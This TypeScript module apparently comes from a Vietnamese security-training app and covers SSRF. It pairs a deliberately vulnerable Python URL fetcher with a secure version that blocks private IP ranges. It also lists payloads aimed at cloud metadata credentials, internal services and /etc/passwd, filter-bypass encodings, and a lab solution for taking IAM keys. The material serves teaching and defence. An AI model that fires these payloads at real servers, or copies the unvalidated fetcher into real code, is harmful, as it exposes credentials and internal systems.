import { VulnModule } from "../vulnerabilities";

export const ssrf: VulnModule = {
  id: "ssrf",
  title: "Server-Side Request Forgery (SSRF)",
  icon: "Globe",
  category: "Server-Side",
  severity: "Critical",
  owaspRef: "A10:2021 - SSRF",
  description:
    "SSRF cho phép attacker khiến server thực hiện HTTP requests đến địa chỉ tùy ý, bao gồm internal network, cloud metadata services, và internal services.",
  howItWorks: `Khi ứng dụng fetch URL do user cung cấp:

# Vulnerable
url = request.args.get('url')
response = requests.get(url)
return response.text

# Attacker request:
?url=http://169.254.169.254/latest/meta-data/  (AWS metadata)
?url=http://localhost:6379/  (Internal Redis)
?url=http://192.168.1.1/admin  (Internal admin panel)

Server thực hiện request thay mặt attacker, bypass firewall rules.`,
  impact: [
    "Truy cập internal services (Redis, Elasticsearch, etc.)",
    "Đọc cloud metadata (AWS/GCP/Azure credentials)",
    "Port scanning internal network",
    "Bypass firewalls và access controls",
    "Remote Code Execution (trong một số trường hợp)",
  ],
  prevention: [
    "Whitelist allowed URLs/domains",
    "Block private IP ranges",
    "Disable HTTP redirects",
    "Sử dụng network segmentation",
    "IMDSv2 cho cloud instances",
  ],
  examples: [
    {
      title: "URL Fetcher / Preview",
      vulnerableCode: `import requests

@app.route('/fetch')
def fetch_url():
    url = request.args.get('url')
    # ❌ No URL validation
    resp = requests.get(url)
    return resp.text`,
      secureCode: `import requests
from urllib.parse import urlparse
import ipaddress

BLOCKED_RANGES = [
    ipaddress.ip_network('10.0.0.0/8'),
    ipaddress.ip_network('172.16.0.0/12'),
    ipaddress.ip_network('192.168.0.0/16'),
    ipaddress.ip_network('127.0.0.0/8'),
    ipaddress.ip_network('169.254.0.0/16'),
]

@app.route('/fetch')
def fetch_url():
    url = request.args.get('url')
    parsed = urlparse(url)
    
    # ✅ Validate scheme
    if parsed.scheme not in ('http', 'https'):
        return 'Invalid scheme', 400
    
    # ✅ Resolve hostname and check IP
    import socket
    ip = socket.gethostbyname(parsed.hostname)
    ip_addr = ipaddress.ip_address(ip)
    
    for network in BLOCKED_RANGES:
        if ip_addr in network:
            return 'Access denied', 403
    
    resp = requests.get(url, allow_redirects=False, timeout=5)
    return resp.text`,
      explanation:
        "Validate URL scheme, resolve DNS, check IP against blocked ranges, disable redirects.",
      exploitExample: `# AWS Metadata
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Internal services
?url=http://localhost:6379/INFO  (Redis)
?url=http://localhost:9200/_cat/indices  (Elasticsearch)
?url=http://localhost:8500/v1/agent/members  (Consul)

# Internal network scanning
?url=http://192.168.1.1
?url=http://10.0.0.1:8080/admin

# File read via file://
?url=file:///etc/passwd

# Bypass filters
?url=http://127.0.0.1 → http://0x7f000001
?url=http://127.0.0.1 → http://2130706433
?url=http://127.0.0.1 → http://0177.0.0.1`,
    },
  ],
  relatedTools: ["Burp Suite", "SSRFmap", "OWASP ZAP"],
  labs: [
    {
      id: "ssrf-lab-1",
      title: "SSRF Lab 1: SSRF to Cloud Metadata",
      difficulty: "Intermediate",
      category: "SSRF",
      description: "Khai thác URL fetcher để truy cập AWS metadata service.",
      objective: "Đọc IAM credentials từ cloud metadata endpoint.",
      hints: [
        "AWS metadata service: 169.254.169.254",
        "Endpoint: /latest/meta-data/",
        "IAM creds: /latest/meta-data/iam/security-credentials/",
      ],
      solution: `?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
→ Tìm role name
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE_NAME]
→ Lấy Access Key, Secret Key, Token`,
      tools: ["Browser", "curl", "Burp Suite"],
      steps: [
        "Identify URL fetcher functionality",
        "Test with external URLs",
        "Try internal: http://localhost",
        "Try metadata: http://169.254.169.254/latest/meta-data/",
        "Enumerate và extract credentials",
      ],
    },
  ],
  references: [
    {
      title: "OWASP SSRF",
      url: "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery",
    },
    {
      title: "PortSwigger SSRF",
      url: "https://portswigger.net/web-security/ssrf",
    },
  ],
};
